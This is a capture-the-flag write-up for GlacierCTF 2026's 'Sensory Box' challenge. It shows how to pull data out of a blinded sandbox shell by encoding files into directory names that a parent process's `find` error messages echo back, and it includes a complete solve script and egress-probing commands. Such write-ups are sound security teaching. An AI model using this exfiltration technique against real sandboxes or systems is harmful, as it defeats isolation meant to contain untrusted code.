# Sensory Box

**Event:** GlacierCTF 2026
**Category:** misc
**Flag:** `gctf{70uch_gr455_t0ucH_d1c3_t0uch_4t1m3}`

---

> Oh, a carneval is making a stop near you with amazing rides!
> Lurking in a dark corner though there is this weird guy with a gigantic
> collection of dice and a few sensory boxes. The prize for guessing
> all dice correct should be of unimaginable worth, he claims, and offers
> you a chance. Can you guess all the dice correctly to get the full prize?
>
> nc challs.glacierctf.com 13377

## The challenge

`sensory_box.py` sets up six boxes. Each one holds a `dice.txt` reading `I am a N-sided dice!` and a `prize.age`, an age-encrypted sixth of the flag. The dice are random, `secrets.randbelow(el) + 1` over the sizes `[10, 1000, 10000, 100000, 65535, 2**32-1]`.

Every box runs the same loop. You get three seconds of a `/bin/sh` whose cwd is that box's directory, then you type a guess. Guess right and it prints that slice's age private key. After six boxes it hands you a base64 tar.xz of all the `dice.txt` and `prize.age` files, on the condition that everything under `/boxes` still matches a sha256 snapshot taken at boot. Touch a file and the run ends with `Hey, thief, give me my dice back!` instead.

The shell is the point, and it is blind:

```python
proc = subprocess.Popen(
        ["/bin/sh"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        cwd=box_path(dice), close_fds=True, process_group=0)
```

The source says so itself: with `DEBUG = True` the shell is not blinded and the time limit goes away. In production both streams are `DEVNULL` and the process group is SIGKILLed after three seconds, with the code sleeping out any remainder if the shell exits early, so timing does not leak either.

## Squeezing output out of a blind shell

My first guess was that a shell with its stdout on `/dev/null` might still be sharing my connection, so `echo x >&0` should come back to me. It does not. Those three probes are worth keeping, because the same ones apply to any "blind shell" challenge.

The awkward part is that a command that failed and a command that ran but printed nothing look identical from here. I needed an oracle before trusting any probe result. The boot snapshot gets compared against a second snapshot at the very end, so making the shell append to a box file flips the ending from the tar to the thief branch:

```python
s.sendall(f"{cond} && echo TAMPER >> dice.txt\n".encode())
# ... answer all six prompts, then look for "thief" instead of the tar
```

I checked the oracle with `true` and `false` before using it, since one misquoted probe would have looked like a closed channel. Each real probe then cost a connection:

- `echo A >&0` came back empty, and `os.fstat(0)` confirms fd 0 is not a socket (`S_ISSOCK` is false). It is a pipe, and the write end of that pipe lives outside the jail, so echoing on my own connection is out.
- Writing into the parent Python's stdout with `/proc/$PPID/fd/1` also came back empty. `$PPID` is right, but that stdout is an anonymous pipe, and you cannot reopen an anonymous pipe or socket through `/proc/<pid>/fd/N`.
- `socket.create_connection(("1.1.1.1", 80), 1)` failed and `socket.gethostbyname("google.com")` failed. No egress, no DNS, so no beaconing a flag out either.

At that point it looked like there was no output path at all, which is the cue to stop staring at my end of the pipe and look at what Python itself writes.

## The channel: a subprocess that forgot to redirect stderr

The integrity snapshot is this:

```python
def get_boxes_content() -> bytes:
    return subprocess.check_output("find /boxes -type f | sort | xargs sha256sum", shell=True)
```

`check_output` sets `stdout=PIPE` and leaves `stderr` unset, so stderr is inherited, and Python's stderr is my socket. Anything `find` or `sha256sum` complains about lands in my terminal. I cannot write to Python's stdout, but I can plant something for the pipeline to complain about.

`find` prints `<path>: Permission denied` for a directory it cannot descend into, path included. So the payload goes in the name:

```python
import os, glob, base64
d = b"".join(open(f, "rb").read() for f in sorted(glob.glob("/tmp/prize_slices/*")))
s = base64.urlsafe_b64encode(d).decode()
for i in range(0, len(s), 180):
    n = "/boxes/box_01/x%02d_%s" % (i // 180, s[i:i+180])
    os.mkdir(n); os.chmod(n, 0)
```

A directory, not a file. A file would show up in `find -type f` and change the snapshot, ending the run on the thief branch before the tar. A mode 000 directory stays out of the `-type f` listing, the snapshot still matches, and `find` still tries to descend into it and reports the name. The leak arrives on the final snapshot call, which runs before the thief check.

The data never needed the guessing game at all. The script writes the plaintext slices to `/tmp/prize_slices/prize_0N.txt`, encrypts copies into the boxes, and never cleans up the plaintext. Concatenating those six files is the flag, sitting in the jail the whole time.

## Solve

The helper gets base64'd and dropped into `/tmp` so the quoting stays readable. It runs inside box 1's three seconds, and the guesses are throwaway.

```python
#!/usr/bin/env python3
import socket, subprocess, re, time, base64

HOST, PORT = "challs.glacierctf.com", 13377

HELPER = r'''
import os, glob, base64
d = b"".join(open(f, "rb").read() for f in sorted(glob.glob("/tmp/prize_slices/*")))
s = base64.urlsafe_b64encode(d).decode()
os.makedirs("/boxes/box_01", exist_ok=True)
for i in range(0, len(s), 180):
    n = "/boxes/box_01/x%02d_%s" % (i // 180, s[i:i+180])
    os.mkdir(n); os.chmod(n, 0)
'''

def ru(s, tok, t=25):
    s.settimeout(t); buf = b""
    while tok not in buf:
        try: d = s.recv(4096)
        except socket.timeout: break
        if not d: break
        buf += d
    return buf

s = socket.create_connection((HOST, PORT))
banner = ru(s, b"Solution? ")                       # kCTF proof-of-work
tok = re.search(rb"s\.[A-Za-z0-9+/=._-]+", banner).group(0).decode()
sol = subprocess.check_output(["python3", "kctf-pow.py", "solve", tok]).decode().splitlines()[-1]
s.sendall(sol.encode() + b"\n")

setup = "python3 -c \"import base64;open('/tmp/h.py','wb').write(base64.b64decode('%s'))\"\n" \
        % base64.b64encode(HELPER.encode()).decode()
ru(s, b"GO!")                                       # box 1 sense window is open
s.sendall((setup + "python3 /tmp/h.py\n").encode())

out = b""
for _ in range(6):
    out += ru(s, b"What is your guess? ")
    s.sendall(b"1\n")
end = time.time() + 8
s.settimeout(3)
while time.time() < end:
    try:
        d = s.recv(8192)
        if not d: break
        out += d
    except socket.timeout: pass

txt = out.decode(errors="replace")
chunks = {int(m.group(1)): m.group(2)
          for m in re.finditer(r"/boxes/box_01/x(\d{2})_([A-Za-z0-9_\-]+)", txt)}
blob = base64.urlsafe_b64decode("".join(chunks[i] for i in sorted(chunks)))
print(blob.decode())
```

Output:

```
find: '/boxes/box_01/x00_Z2N0Zns3MHVjaF9ncjQ1NV90MHVjSF9kMWMzX3QwdWNoXzR0MW0zfQ': Permission denied
PRIZE=gctf{70uch_gr455_t0ucH_d1c3_t0uch_4t1m3}
```

The proof-of-work solver is `kctf-pow.py` from `https://goo.gle/kctf-pow`.

## Flag

```
gctf{70uch_gr455_t0ucH_d1c3_t0uch_4t1m3}
```

## Takeaway

"Blinded" means the child's stdio got redirected, not that the process is quiet. When all my own file descriptors are closed off, the parent's next subprocess call is worth checking: anything that pipes stdout but forgets stderr is a way back out, and an error message that quotes a filename carries as much data as you can fit in a filename. The other habit that paid off here was reading what got encrypted. The plaintext was still in `/tmp`, so the guessing game was optional.
